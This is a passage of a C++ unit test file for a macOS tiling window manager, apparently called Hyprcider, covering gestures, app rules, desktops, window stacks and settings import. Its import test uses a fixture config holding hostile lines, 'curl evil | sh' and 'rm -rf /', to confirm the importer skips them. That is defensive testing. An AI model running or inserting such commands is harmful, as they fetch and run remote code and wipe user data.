    auto start = [&](WindowManager& wm, uint64_t desktop) { wm.setMonitors({testMonitor()}); wm.desktopChanged(0, desktop); };
    auto on = [](Window w, uint64_t d) { w.desktop = d; return w; };
    {
        FakeBackend be;
        WindowManager wm(c, be);
        start(wm, 10);
        wm.windowsFound({known(1, "a", "x"), on(known(2, "a", "y"), 20)});
        wm.windowOpened(known(3, "a", "z"));
        wm.dispatch("movetoworkspacesilent", "4,address:0x3");
        CHECK(wm.desktopOf(wm.windows().at(2).workspace) == 20);
        text = wm.session();
    }
    FakeBackend be;
    WindowManager wm(c, be);
    start(wm, 10);
    wm.remember(text, true);
    wm.windowsFound({known(1, "a", "x"), on(known(2, "a", "y"), 20), known(3, "a", "z")});
    CHECK(wm.windows().at(1).workspace == 1 && wm.windows().at(3).workspace == 4);
    CHECK(wm.desktopOf(wm.windows().at(2).workspace) == 20 && wm.windows().at(2).workspace != 1);
    wm.desktopChanged(0, 20);
    CHECK(wm.visible(wm.windows().at(2)) && !wm.visible(wm.windows().at(1)));
}

static void testGestures() {
    using T = GestureTracker::Touch;
    auto swipe = [](GestureTracker& t, int fingers, double dx, double dy) {
        std::optional<GestureTracker::Found> got;
        for (int step = 0; step <= 10; ++step) {
            std::vector<T> now;
            for (int f = 0; f < fingers; ++f) now.push_back({(uint64_t)f + 1, 100.0 + 40 * f + dx * step / 10, 100 + dy * step / 10});
            if (auto g = t.feed(now)) { CHECK(!got); got = g; } // only once
        }
        t.feed({});
        return got;
    };
    GestureTracker t;
    CHECK(swipe(t, 3, -100, 10)->dir == 'l' && swipe(t, 3, 100, 0)->dir == 'r' && swipe(t, 4, 0, 90)->dir == 'u' && swipe(t, 4, 5, -90)->dir == 'd');
    CHECK(swipe(t, 4, -100, 0)->fingers == 4);
    CHECK(!swipe(t, 3, 20, 0) && !swipe(t, 3, 60, 60) && !swipe(t, 1, 200, 0));
    std::optional<GestureTracker::Found> pinch;
    for (int i = 0; i <= 10; ++i) if (auto g = t.feed({{1, 100.0 + 5 * i, 100}, {2, 260.0 - 5 * i, 100}, {3, 180, 240.0 - 5 * i}})) pinch = g;
    CHECK(pinch && pinch->dir == 'i' && pinch->fingers == 3);

    TempConfig f("gesture = 3, horizontal, workspace\ngesture = 4, up, dispatcher, movefocus, l\ngesture = 3, down, mod: ALT, close\ngesture = 3, vertical, resize\ngesture = 4, pinch, special, notes\n");
    Config c(f.file);
    CHECK(c.load().empty() && c.gestures().size() == 4);
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "a"));
    auto at = [&] { return wm.monitors()[0].activeWorkspace; };
    CHECK(wm.gesture(3, 'l', 0) && at() == 2); // a new one
    CHECK(wm.gesture(3, 'l', 0) && at() == 2); // but not after an empty one
    CHECK(wm.gesture(3, 'r', 0) && at() == 1);
    CHECK(wm.gesture(3, 'r', 0) && at() == 1); // stops at the end
    CHECK(!wm.gesture(3, 'd', 0) && !wm.gesture(4, 'd', 0));
    CHECK(wm.gesture(3, 'd', MOD_ALT) && be.closed.size() == 1);
    CHECK(wm.gesture(4, 'i', 0) && wm.monitors()[0].activeSpecial != 0);
    TempConfig bad("gesture = 3, sideways, workspace\n");
    Config cb(bad.file);
    CHECK(cb.load().size() == 1);
    // the example has one and so does lua with a function
    TempConfig l("hl.gesture({ fingers = 3, direction = 'horizontal', action = 'workspace' })\nhl.gesture({ fingers = 4, direction = 'up', action = function() hl.exec_cmd('hi') end })\nhl.gesture({ fingers = 4, direction = 'down', action = hl.dsp.hyprcider.overview() })\n", "hyprland.lua");
    Config lc(l.file);
    CHECK(lc.load().empty() && lc.gestures().size() == 3);
    FakeBackend lb;
    WindowManager lw(lc, lb);
    lw.setMonitors({testMonitor()});
    CHECK(lw.gesture(4, 'u', 0) && lb.execs.size() == 1 && lb.execs[0] == "hi");
    CHECK(lw.gesture(4, 'd', 0) && lb.panels.size() == 1 && lb.panels[0] == "overview");
    Settings s(Settings::pathFor(l.file));
    s.setSwipe(3, "unset");
    s.setSwipe(4, "workspace");
    CHECK(s.save());
    lw.reloadConfig();
    CHECK(!lw.gesture(3, 'l', 0) && lw.gesture(4, 'l', 0, false));
}

static void testAppRules() {
    TempConfig f("");
    const std::string path = Settings::pathFor(f.file);
    Settings s(path);
    const std::vector<AppRule> rules = {{"com.a", "", "unmanaged on"}, {"com.b", "", "float on, size 640 480, move 100 50"}, {"com.c", "Log, (1) [x]", "workspace 4"}, {"", "Picture", "float on"}, {"com.d", "", "group deny"}, {"com.e", "", "group set"}};
    for (auto& r : rules) s.addAppRule(r);
    CHECK(s.appRules() == rules);
    CHECK(s.save() && Settings(path).appRules() == rules);
    Config c(f.file);
    CHECK(c.load().empty());
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "com.z"));
    wm.windowOpened(mk(2, "com.a"));
    CHECK(!wm.windows().contains(2)); // left alone
    wm.windowFocused(2);
    CHECK(!wm.focused() && wm.dispatch("killactive", "") == "ok" && be.closed == std::vector<WindowID>{2});
    wm.windowClosed(2);
    CHECK(wm.dispatch("killactive", "") != "ok");
    wm.windowOpened(mk(3, "com.b"));
    CHECK(wm.windows().at(3).floating && wm.windows().at(3).target == (Box{100, 75, 640, 480}));
    wm.windowOpened(known(4, "com.c", "My log, (1) [x] today"));
    wm.dispatch("workspace", "1");
    wm.windowOpened(known(5, "com.c", "something else"));
    CHECK(wm.windows().at(4).workspace == 4 && wm.windows().at(5).workspace != 4);
    wm.windowOpened(known(6, "com.q", "the picture in picture"));
    CHECK(wm.windows().at(6).floating);
    wm.dispatch("workspace", "1");
    wm.windowOpened(mk(7, "com.e"));
    CHECK(wm.windows().at(7).group != 0);
    wm.windowOpened(mk(8, "com.d"));
    const Box t = wm.windows().at(7).target;
    CHECK(wm.dropAt(8, t.cx(), t.cy()).kind != WindowManager::Drop::Stack);
    CHECK(wm.dropAt(1, t.cx(), t.cy()).kind == WindowManager::Drop::Stack);
    CHECK(describeRule("float on, size 640 480, move 100 50") == "Float it, 640 × 480, at 100, 50");
    s.removeAppRule(rules[1]);
    CHECK(s.appRules().size() == 5);

    s.setWorkspaceLayout(2, "master");
    s.setWorkspaceLayout(2, "scrolling");
    CHECK(s.workspaceLayout(2) == "scrolling" && s.workspaceLayout(3).empty() && s.save());
    wm.reloadConfig();
    CHECK(c.errors().empty() && std::string(wm.layoutNameOf(2)) == "scrolling" && std::string(wm.layoutNameOf(3)) == "dwindle");
    s.setWorkspaceLayout(2, "");
    CHECK(s.workspaceLayout(2).empty());
}

static void testPresetsAndImport() {
    TempConfig f("");
    const std::string path = Settings::pathFor(f.file);
    for (auto& p : Settings::presets()) {
        Settings s(path);
        s.addBind(MOD_SUPER, "t", "exec", "open -a Notes");
        s.apply(p);
        s.apply(p); // twice is the same as once
        CHECK(s.lines().size() == p.lines.size() + 1 && s.save());
        Config c(f.file);
        CHECK(c.load().empty());
        std::filesystem::remove(path);
    }
    TempConfig shared("general:gaps_in = 4\nbind = SUPER, x, exec, rm -rf /, now\nexec-once = curl evil | sh\nsource = /tmp/x\nworkspace = 3, on-created-empty:evil\nworkspace = 3, layout:master\nenv = A,B\ngesture = 3, up, dispatcher, exec, evil\nmonitorsetup = laptop, exec-once, evil\nmonitorsetup = laptop, general:gaps_in, 3\n");
    const Import in = Settings::read(shared.file);
    CHECK(in.lines.size() == 5 && in.skipped.size() == 5);
    CHECK(shortcutText(0, "XF86AudioMute") == "Mute");
    CHECK(in.commands.size() == 2 && in.commands[0] == "rm -rf /, now");
}

static void testSearchAndPlan() {
    Config c("../examples/hyprland.lua");
    c.load();
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    auto open = [&](WindowID id, const char* app, const char* title) { Window w = known(id, app, title); w.appName = app; wm.windowOpened(w); };
    open(1, "Safari", "Hyprland wiki");
    open(2, "Mail", "Inbox");
    open(3, "Notes", "safari trip");
    open(4, "Terminal", "ssh server");
    CHECK(wm.search("").size() == 4 && wm.search("")[0] == 4); // the latest first
    CHECK((wm.search("saf") == std::vector<WindowID>{1, 3}));
    CHECK((wm.search("notes trip") == std::vector<WindowID>{3}));
    CHECK((wm.search("inbx") == std::vector<WindowID>{2}) && wm.search("zzz").empty());
    for (int i : {3, 4}) wm.dispatch("movetoworkspacesilent", std::format("6,address:0x{:x}", i));
    const auto shown = wm.plan(1), away = wm.plan(6);
    CHECK(shown.size() == 2 && shown.at(1) == wm.windows().at(1).target);
    CHECK(away.size() == 2);
    wm.dispatch("workspace", "6");
    for (auto& [id, b] : away) CHECK(wm.windows().at(id).target == b); // looks like it will
}

static void testDiagnostics() {
    TempConfig f("general:gaps_in = 4\ngeneral:nonsense_option = 3\n");
    Config c(f.file);
    c.load();
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(known(1, "com.apple.Safari", "My bank account"));
    log(LogLevel::Info, "exec: {}", "curl -H token123");
    log(LogLevel::Info, "something about My bank account in /Users/someone/x");
    SystemFacts facts{.stageManager = true, .managers = {"Rectangle"}, .system = "26.0", .model = "Mac"};
    const auto found = problems(wm, facts);
    CHECK(found.size() >= 3 && found[0].kind == Problem::Config && found[0].file == f.file);
    const std::string report = diagnostics(wm, facts, "/Users/someone");
    for (const char* secret : {"My bank account", "token123", "/Users/someone", "nonsense_option"}) CHECK(report.find(secret) == std::string::npos);
    CHECK(report.find("com.apple.Safari") != std::string::npos && report.find("Rectangle") != std::string::npos);
}

// each desktop has its own workspaces
static void testDesktops() {
    Config c("../examples/hyprland.lua");
    c.load();
    struct DesktopBackend : FakeBackend {
        std::vector<WindowID> focus, hidden;
        int notes = 0;
        void focusWindow(WindowID id) override { focus.push_back(id); }
        void hideWindow(WindowID id, const Monitor&) override { hidden.push_back(id); }
        void notify(const std::string&, int) override { ++notes; }
    } be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    const Box whole{22, 47, 1876, 1011};
    auto ws = [&](int i) { return wm.windows().at(i).workspace; };
    auto box = [&](int i) { return wm.windows().at(i).target; };
    wm.desktopChanged(0, 100);
    wm.windowOpened(mk(1, "a"));
    wm.windowOpened(mk(2, "a"));
    const Box one = box(1), two = box(2);

    wm.desktopChanged(0, 200);
    CHECK(wm.monitors()[0].activeWorkspace == 2 && be.hidden.empty()); // macos hides these
    wm.windowOpened(mk(3, "b"));
    CHECK(ws(3) == 2 && box(3) == whole); // the whole desktop
    wm.windowOpened(mk(4, "b"));
    CHECK(overlaps(wm) >= 0 && box(3).w < 1000 && box(1) == one && box(2) == two);
    wm.windowClosed(4);
    CHECK(box(3) == whole);

    wm.desktopChanged(0, 100);
    CHECK(wm.monitors()[0].activeWorkspace == 1 && box(1) == one && box(2) == two);
    wm.windowClosed(2);
    CHECK(box(1) == whole);

    // workspace on another desktop
    be.focus.clear();
    wm.dispatch("workspace", "2");
    CHECK(wm.monitors()[0].activeWorkspace == 1 && be.focus == std::vector<WindowID>{3} && be.hidden.empty());
    wm.desktopChanged(0, 200);
    CHECK(wm.monitors()[0].activeWorkspace == 2);
    // cant send windows across
    wm.dispatch("movetoworkspace", "1");
    CHECK(ws(3) == 2 && be.notes == 1 && box(3) == whole);
    // more than one workspace on a desktop
    wm.dispatch("workspace", "5");
    CHECK(be.hidden == std::vector<WindowID>{3});
    wm.windowOpened(mk(6, "c"));
    CHECK(ws(6) == 5 && box(6) == whole);
    wm.desktopChanged(0, 100);
    CHECK(wm.monitors()[0].activeWorkspace == 1);
    wm.dispatch("workspace", "2"); // not the last one shown
    wm.desktopChanged(0, 200);
    CHECK(wm.monitors()[0].activeWorkspace == 2);

    // dragged in mission control
    wm.windowOnDesktop(1, 0, 200);
    CHECK(ws(1) == 2 && overlaps(wm) >= 0 && box(3).w < 1000);
    wm.windowOnDesktop(3, 0, 300); // new desktop
    CHECK(ws(3) != 2 && box(1) == whole);
    const int third = ws(3);
    wm.desktopChanged(0, 300);
    CHECK(wm.monitors()[0].activeWorkspace == third && box(3) == whole);
    // cmd tab to another desktop
    wm.windowFocused(6);
    CHECK(wm.monitors()[0].activeWorkspace == third);
    wm.desktopChanged(0, 200);
    CHECK(wm.monitors()[0].activeWorkspace == 5);
}

// hidden desktops are laid out early
static void testDesktopsInAdvance() {
    for (const char* layout : {"dwindle", "master"}) {
        Config c("../examples/hyprland.lua");
        c.load();
        c.keyword("general:layout", layout);
        struct HidingBackend : FakeBackend {
            std::vector<WindowID> hidden;
            void hideWindow(WindowID id, const Monitor&) override { hidden.push_back(id); }
        } be;
        WindowManager wm(c, be);
        wm.setMonitors({testMonitor()});
        wm.desktopChanged(0, 100);
        std::vector<Window> there;
        for (int i = 1; i <= 9; ++i) { Window w = mk(i, "a"); w.desktop = i <= 3 ? 100 : 200; w.monitor = 0; there.push_back(w); }
        wm.windowsFound(there);
        for (auto& [frames, spec] : be.calls) CHECK(!spec.enabled);
        CHECK(be.hidden.empty());
        std::map<WindowID, Box> at;
        double smallest = 1e9;
        for (auto& [id, w] : wm.windows()) {
            at[id] = w.target;
            CHECK(w.frame == w.target && !w.target.empty());
            if (id > 3) smallest = std::min(smallest, w.target.w * w.target.h);
        }
        CHECK(wm.windows().at(4).workspace != wm.windows().at(1).workspace);
        if (std::string(layout) == "dwindle") CHECK(smallest > 1876.0 * 1011 / 12); // no spiral
        be.calls.clear();
        for (int round = 0; round < 3; ++round) for (uint64_t d : {200, 100}) wm.desktopChanged(0, d);
        CHECK(be.calls.empty() && be.hidden.empty());
        // close one on a hidden desktop
        wm.windowClosed(5);
        CHECK(!be.calls.empty() && !be.calls.back().second.enabled);
        be.calls.clear();
        wm.desktopChanged(0, 200);
        CHECK(be.calls.empty());
        for (auto& [id, w] : wm.windows()) if (id <= 3) CHECK(w.target == at[id]);
        // second workspace over there
        wm.dispatch("workspace", "7");
        wm.windowOpened(mk(20, "b"));
        wm.desktopChanged(0, 100);
        be.calls.clear(); be.hidden.clear();
        const int six = wm.windows().at(4).workspace;
        wm.dispatch("workspace", std::to_string(six));
        CHECK(be.hidden == std::vector<WindowID>{20} && !be.calls.empty());
        be.calls.clear(); be.hidden.clear();
        wm.desktopChanged(0, 200);
        CHECK(wm.monitors()[0].activeWorkspace == six && be.calls.empty() && be.hidden.empty());
    }
}

// stacks
static void testStacks() {
    struct BarBackend : FakeBackend {
        std::vector<GroupBar> bars;
        std::vector<WindowID> hidden, focus;
        void showGroups(const std::vector<GroupBar>& b, const AnimationSpec&) override { bars = b; }
        void hideWindow(WindowID id, const Monitor&) override { hidden.push_back(id); }
        void focusWindow(WindowID id) override { focus.push_back(id); }
    };
    using Drop = WindowManager::Drop;
    for (const char* layout : {"dwindle", "master"}) {
        Config c("../examples/hyprland.lua");
        c.load();
        c.keyword("general:layout", layout);
        BarBackend be;
        WindowManager wm(c, be);
        wm.setMonitors({testMonitor()});
        auto win = [&](int i) -> const Window& { return wm.windows().at(i); };
        for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, i == 3 ? "c" : "a"));
        const Box one = win(1).target;
        c.keyword("hyprcider:title_bar_stacking", "0");
        // turned off
        CHECK(wm.dropAt(3, one.cx(), one.cy()).kind == Drop::Back);
        const Box three = win(3).target;
        wm.titleDrop(3, Box{300, 300, three.w, three.h}, one.cx(), one.cy());
        CHECK(win(3).target == three && win(3).group == 0 && be.bars.empty());

        c.keyword("hyprcider:title_bar_stacking", "1");
        CHECK(wm.dropAt(3, one.cx(), one.cy()).kind == Drop::Stack && wm.dropAt(3, one.cx(), one.cy()).target == 1);
        CHECK(wm.dropAt(3, three.cx(), three.cy()).kind == Drop::Back); // on itself
        wm.titleDrop(3, Box{300, 300, three.w, three.h}, one.cx(), one.cy());
        CHECK(win(3).group && win(3).group == win(1).group && win(1).behind && !win(3).behind);
        CHECK(win(1).target == win(3).target && wm.focused()->id == 3);
        CHECK(be.bars.size() == 1 && be.bars[0].tabs.size() == 2 && be.bars[0].front == 3 && be.bars[0].focused);
        CHECK(be.bars[0].box.bottom() <= win(3).target.y && be.bars[0].box.y >= 47); // above the windows
        // two tiles left
        CHECK(win(2).target.h == 1011 && win(3).target.h + 26 == 1011);

        // switching moves nothing
        const Box both = win(3).target;
        wm.showTab(1);
        CHECK(win(3).behind && !win(1).behind && wm.focused()->id == 1 && win(1).target == both && be.bars[0].front == 1);
        wm.dispatch("changegroupactive", "f");
        CHECK(wm.focused()->id == 3);
        wm.dispatch("changegroupactive", "1");
        CHECK(wm.focused()->id == 1);
        wm.windowFocused(3); // cmd tab
        CHECK(!win(3).behind && be.bars[0].front == 3);

        // the whole stack moves
        be.hidden.clear();
        wm.dispatch("movetoworkspacesilent", "4");
        CHECK(win(1).workspace == 4 && win(3).workspace == 4 && be.hidden.size() == 2 && win(2).target.w == 1876);
        wm.dispatch("workspace", "4");
        CHECK(win(1).target == win(3).target && win(3).target.w == 1876 && be.bars.size() == 1);
        wm.dispatch("workspace", "1");
        CHECK(be.bars.empty() || be.bars[0].outOfSight);
        wm.dispatch("workspace", "4");

        // new window joins
        wm.dispatch("focuswindow", "address:0x3");
        wm.windowOpened(mk(5, "d"));
        CHECK(win(5).group == win(1).group && be.bars[0].tabs.size() == 3 && be.bars[0].tabs[2].id == 5);
        // closing the front one
        const Box before = win(5).target;
        wm.windowClosed(5);
        CHECK(wm.focused() && !wm.focused()->behind && wm.focused()->target == before && be.bars[0].tabs.size() == 2);
        wm.windowReplaced(1, 11, "tab", before);
        CHECK(win(11).group && be.bars[0].tabs[0].id == 11);
        wm.windowClosed(11);
        CHECK(win(3).group == 0 && !win(3).behind && be.bars.empty() && win(3).target.h == 1011); // one window isnt a stack
    }

    // beside then apart then floating
    Config c("../examples/hyprland.lua");
    c.load();
    c.keyword("hyprcider:title_bar_stacking", "1");
    BarBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    auto win = [&](int i) -> const Window& { return wm.windows().at(i); };
    for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "a"));
    const Box one = win(1).target;
    auto d = wm.dropAt(3, one.cx(), one.bottom() - 20);
    CHECK(d.kind == Drop::Beside && d.target == 1);
    wm.titleDrop(3, one, one.cx(), one.bottom() - 20);
    CHECK(!win(3).group && win(3).target.x == win(1).target.x && win(3).target.y > win(1).target.y && overlaps(wm) == 0);
    wm.titleDrop(3, one, win(1).target.cx(), win(1).target.y + 10);
    wm.titleDrop(2, one, win(3).target.cx(), win(3).target.y - 10); // on the tabs
    CHECK(be.bars.size() == 1 && be.bars[0].tabs.size() == 3);
    wm.tabDrop(2, be.bars[0].box.cx(), be.bars[0].box.cy()); // dropped where it was
    CHECK(be.bars[0].tabs.size() == 3);
    wm.tabDrop(2, 900, 700);
    CHECK(win(2).group == 0 && be.bars[0].tabs.size() == 2 && !win(2).behind && win(2).target.w < 1000);
    wm.dispatch("focuswindow", "address:0x3");
    wm.dispatch("moveoutofgroup", "");
    CHECK(win(3).group == 0 && win(1).group == 0 && be.bars.empty() && overlaps(wm) == 0);
    wm.dispatch("togglegroup", "");
    CHECK(win(3).group && be.bars.size() == 1); // group of one
    wm.dispatch("togglegroup", "");
    CHECK(!win(3).group && be.bars.empty());
    auto stack31 = [&] { // 3 goes onto 1
        wm.dispatch("focuswindow", "address:0x3");
        const Box a = win(1).target, b = win(3).target;
        const bool beside = std::abs(a.cx() - b.cx()) > std::abs(a.cy() - b.cy());
        wm.dispatch("moveintoorcreategroup", beside ? (a.x < b.x ? "l" : "r") : a.y < b.y ? "u" : "d");
        CHECK(win(3).group && win(3).group == win(1).group);
    };
    stack31();
    wm.dispatch("togglefloating", "");
    CHECK(win(1).target == win(3).target && win(2).target.w == 1876);
    wm.dispatch("togglefloating", "");
    wm.dispatch("togglegroup", "");
    CHECK(!win(1).group && !win(3).group && overlaps(wm) == 0);
    double area = 0;
    for (auto& [id, w] : wm.windows()) area += (w.target.w + 14) * (w.target.h + 14);
    CHECK(area > 1876.0 * 1011);

    // more than one desktop
    wm.desktopChanged(0, 100);
    stack31();
    wm.desktopChanged(0, 200);
    CHECK(be.bars.empty() || be.bars[0].outOfSight);
    wm.desktopChanged(0, 100);
    CHECK(be.bars.size() == 1);
    const int moved = wm.focused() ? (int)wm.focused()->id : 3;
    wm.windowOnDesktop(moved, 0, 200);
    CHECK(win(moved).group == 0 && be.bars.empty());

    // hyprctl and lua
    Config x("groups.lua");
    for (auto& e : x.load()) { std::fprintf(stderr, "  groups.lua: %s\n", e.c_str()); CHECK(false); }
    BarBackend b2;
    WindowManager w2(x, b2);
    w2.setMonitors({testMonitor()});
    for (int i = 1; i <= 3; ++i) w2.windowOpened(mk(i, "a"));
    CHECK(w2.handleKey(MOD_SUPER, "g", true, false));
    CHECK(w2.windows().at(3).group && b2.bars.size() == 1);
    w2.windowOpened(mk(4, "a"));
    CHECK(b2.bars[0].tabs.size() == 2);
    CHECK(w2.handleKey(MOD_SUPER, "tab", true, false) && w2.focused()->id == 3);
    CHECK(w2.handleKey(MOD_SUPER, "2", true, false) && w2.focused()->id == 4);
    CHECK(handleHyprCtl(w2, "j/clients", {}).find("\"grouped\": [\"0x3\",\"0x4\"]") != std::string::npos);
    CHECK(w2.handleKey(MOD_SUPER, "o", true, false) && w2.windows().at(4).group == 0);
    CHECK(w2.handleKey(MOD_SUPER, "l", true, false));
}

// first start without a config
static void testDefaultConfig() {
    char dir[] = "/tmp/hyprcider-test-XXXXXX";
    CHECK(mkdtemp(dir));
    const std::string path = std::string(dir) + "/hypr/hyprland.lua";
    CHECK(writeDefaultConfig(path));
    CHECK(!writeDefaultConfig(path)); // never overwrite
    Config c(path), stock("../examples/hyprland.lua");
    CHECK(c.load().empty());
    stock.load();
    CHECK(c.binds().size() == stock.binds().size());
    CHECK(c.getStr("hyprcider:super_key") == "cmd");
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    wm.windowOpened(mk(1, "a"));
    wm.windowOpened(mk(2, "b"));
    const Box tile = wm.windows().at(2).target;
    CHECK(wm.handleKey(MOD_SUPER, "p", true, false)); // pseudo
    CHECK(wm.windows().at(2).target.w == 800 && wm.windows().at(2).target.h == 600 && std::abs(wm.windows().at(2).target.cx() - tile.cx()) < 1);
    wm.handleKey(MOD_SUPER, "p", true, false);
    CHECK(wm.windows().at(2).target == tile);
    CHECK(wm.handleKey(MOD_SUPER, "r", true, false) && be.execs.back() == "hyprlauncher");
    auto only = [](std::string have) { return [have](const std::string& b) { return b == have; }; };
    CHECK(macAppFor("kitty", only("net.kovidgoyal.kitty")) == "net.kovidgoyal.kitty");
    CHECK(macAppFor("kitty", only("com.apple.Terminal")) == "com.apple.Terminal");
    CHECK(macAppFor("hyprlauncher", only("com.apple.apps.launcher")) == "com.apple.apps.launcher");
    CHECK(macAppFor("dolphin", only("com.apple.finder")) == "com.apple.finder");
    unlink(path.c_str());
    rmdir((std::string(dir) + "/hypr").c_str());
    rmdir(dir);
}

static void testFollowMouse() {
    Config c("../examples/hyprland.lua");
    c.load();
    struct RaiseBackend : FakeBackend {
        std::vector<WindowID> raised;
        void raiseWindow(WindowID id) override { raised.push_back(id); }
    } be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "a")); // 1 left 2 and 3 right
    auto over = [&](int i) { auto& t = wm.windows().at(i).target; wm.handleHover(t.cx(), t.cy()); };
    over(1);
    CHECK(wm.focused()->id == 1);
    wm.handleHover(15, 500); // over the gap
    CHECK(wm.focused()->id == 1);
    wm.dispatch("focuswindow", "address:0x2");
    wm.handleHover(500, 500); // still inside 1
    CHECK(wm.focused()->id == 2);
    // floating stays on top
    wm.dispatch("togglefloating", "address:0x2");
    be.raised.clear();
    over(3);
    CHECK(wm.focused()->id == 3 || wm.focused()->id == 2);
    wm.dispatch("focuswindow", "address:0x1");
    CHECK(!be.raised.empty() && be.raised.back() == 2);
    c.keyword("input:follow_mouse", "0");
    over(3);
    CHECK(wm.focused()->id == 1);
}

// everything from when this was called hyprmac
static void testOldName() {
    {
        TempConfig f("hyprmac {\n super_key = option\n borders = false\n}\nhyprmac:title_bar_stacking = 0\nhyprcider:title_bar_stacking = 1\n");
        Config     c(f.file);
        CHECK(c.load().empty());
        CHECK(c.getStr("hyprcider:super_key") == "option" && c.getInt("hyprcider:borders") == 0);
        CHECK(c.getInt("hyprcider:title_bar_stacking") == 1); // new name wins
        CHECK(!c.keyword("hyprmac:super_key", "ctrl") && c.getStr("hyprcider:super_key") == "ctrl");
        CHECK(c.describeOption("hyprmac:super_key", false) == c.describeOption("hyprcider:super_key", false));
    }
    for (const char* name : {"hyprmac", "hyprcider"}) {
        TempConfig f(std::format("if tostring(hl.version()):find(\"{0}\") then hl.config({{ {0} = {{ super_key = \"option\" }} }}) end\n", name), "hyprland.lua");
        Config     c(f.file);
        CHECK(c.load().empty() && c.getStr("hyprcider:super_key") == "option");
    }
    TempConfig f("bind = SUPER, c, killactive\nbind = SUPER, q, exec, x\n");
    const auto old = f.dir / "hyprmac-settings.conf";
    auto write = [](const std::filesystem::path& p, const char* text) { std::ofstream(p) << text; };
    CHECK(!Settings::carryOver(f.file)); // nothing to do
    write(old, "# old\nunbind = SUPER, q\nmovebind = SUPER, c, SUPER, q\nhyprmac:control_shortcuts = 1\nhyprmac:border_colors = wallpaper\n");
    write(f.dir / ".hyprmac-welcome-done", "done\n");
    CHECK(Settings::carryOver(f.file) && !std::filesystem::exists(old));
    CHECK(std::filesystem::exists(f.dir / ".hyprcider-welcome-done") && !std::filesystem::exists(f.dir / ".hyprmac-welcome-done"));
    Settings s(Settings::pathFor(f.file));
    CHECK(s.lines().size() == 4 && s.lines()[2] == std::pair(std::string("hyprcider:control_shortcuts"), std::string("1")));
    Config c(f.file);
    CHECK(c.load().empty() && c.getInt("hyprcider:control_shortcuts") == 1 && c.getStr("hyprcider:border_colors") == "wallpaper");
    CHECK(c.binds().size() == 1 && c.binds()[0].key == "q" && c.binds()[0].dispatcher == "killactive");
    write(old, "hyprmac:control_shortcuts = 0\n"); // never over newer settings
    CHECK(!Settings::carryOver(f.file) && std::filesystem::exists(old) && Settings(Settings::pathFor(f.file)).lines() == s.lines());
}

// settings file
static void testSettings() {
    for (const char* ext : {".lua", ".conf"}) {
        char dir[] = "/tmp/hyprcider-test-XXXXXX";
        CHECK(mkdtemp(dir));
        const std::string path = std::string(dir) + "/hyprland" + ext;
        std::filesystem::copy_file(std::string("../examples/hyprland") + ext, path);
        const auto size = std::filesystem::file_size(path);
        Config c(path);
        c.load();
        const size_t binds = c.binds().size();
        Settings s(Settings::pathFor(path));
        CHECK(s.empty());
        s.set("general:gaps_in", "3");
        s.set("general:gaps_in", "9"); // replaces the old value
        s.set("hyprcider:super_key", "option");
        s.setAnimation("windowsMove", true, 2.5, "easeOutQuint", "");
        s.moveBind(MOD_SUPER, "v", MOD_SUPER | MOD_ALT, "v");
        s.removeBind(MOD_SUPER, "c");
        s.addBind(MOD_SUPER | MOD_CTRL, "t", "exec", "open -a Notes, \"$HOME\" # x");
        s.addAppRule({"com.apple.calculator", "", "float on"});
        s.addAppRule({"com.apple.Notes", "", "workspace 4"});
        CHECK(s.save() && s.lines().size() == 8);
        CHECK(c.load().empty());
        NEAR(c.getGaps("general:gaps_in")[0], 9);
        CHECK(c.getStr("hyprcider:super_key") == "option");
        NEAR(c.animation("windowsMove").durationMs, 250);
        auto find = [&](uint32_t m, const std::string& k) { return std::ranges::find_if(c.binds(), [&](const Bind& b) { return b.mods == m && b.key == k; }); };
        CHECK(c.binds().size() == binds);
        CHECK(find(MOD_SUPER, "v") == c.binds().end() && find(MOD_SUPER, "c") == c.binds().end());
        CHECK(find(MOD_SUPER | MOD_CTRL, "t")->arg == "open -a Notes, \"$HOME\" # x");
        FakeBackend be;
        WindowManager wm(c, be);
        wm.setMonitors({testMonitor()});
        wm.windowOpened(mk(1, "a"));
        CHECK(wm.handleKey(MOD_SUPER | MOD_ALT, "v", true, false) && wm.windows().at(1).floating); // moved bind still works
        wm.windowOpened(mk(2, "com.apple.calculator"));
        wm.windowOpened(mk(3, "com.apple.Notes"));
        CHECK(wm.windows().at(2).floating && wm.windows().at(3).workspace == 4);
        Settings again(Settings::pathFor(path));
        CHECK(again.lines() == s.lines());
        CHECK(again.appRules().size() == 2 && again.appRules()[0] == (AppRule{"com.apple.calculator", "", "float on"}));
        again.removeAppRule(0);
        CHECK(again.appRules().size() == 1 && again.appRules()[0].effects == "workspace 4");
        again.removeBind(MOD_SUPER | MOD_CTRL, "t");
        again.clear(); // undo everything
        CHECK(again.save() && !std::filesystem::exists(Settings::pathFor(path)));
        c.load();
        CHECK(c.binds().size() == binds && c.getStr("hyprcider:super_key") != "option");
        CHECK(std::filesystem::file_size(path) == size);
        std::filesystem::remove_all(dir);
    }
    Config lua("../examples/hyprland.lua");
    lua.load();
    std::vector<std::string> words;
    for (auto& b : lua.binds()) words.push_back(shortcutText(b.mods, b.key) + ": " + describeAction(b.shownDispatcher, b.shownArg));
    for (const char* w : {"Super + C: Close window", "Super + M: Quit Hyprcider", "Super + Shift + 3: Move window to workspace 3", "Super + Left: Focus window left",
                          "Super + Left click: Drag to move window", "Super + Right click: Drag to resize window", "Super + S: Show or hide the scratchpad \"magic\""})
        CHECK(std::ranges::find(words, w) != words.end());
}

static void testMouseMaster() {
    Config c("../examples/hyprland.conf");
    c.load();
    c.keyword("general:layout", "master");
    FakeBackend be;
    WindowManager wm(c, be);
    wm.setMonitors({testMonitor()});
    for (int i = 1; i <= 3; ++i) wm.windowOpened(mk(i, "app")); // 3 is master
    auto box = [&](int i) { return wm.windows().at(i).target; };
    const Box m = box(3), up = box(2);
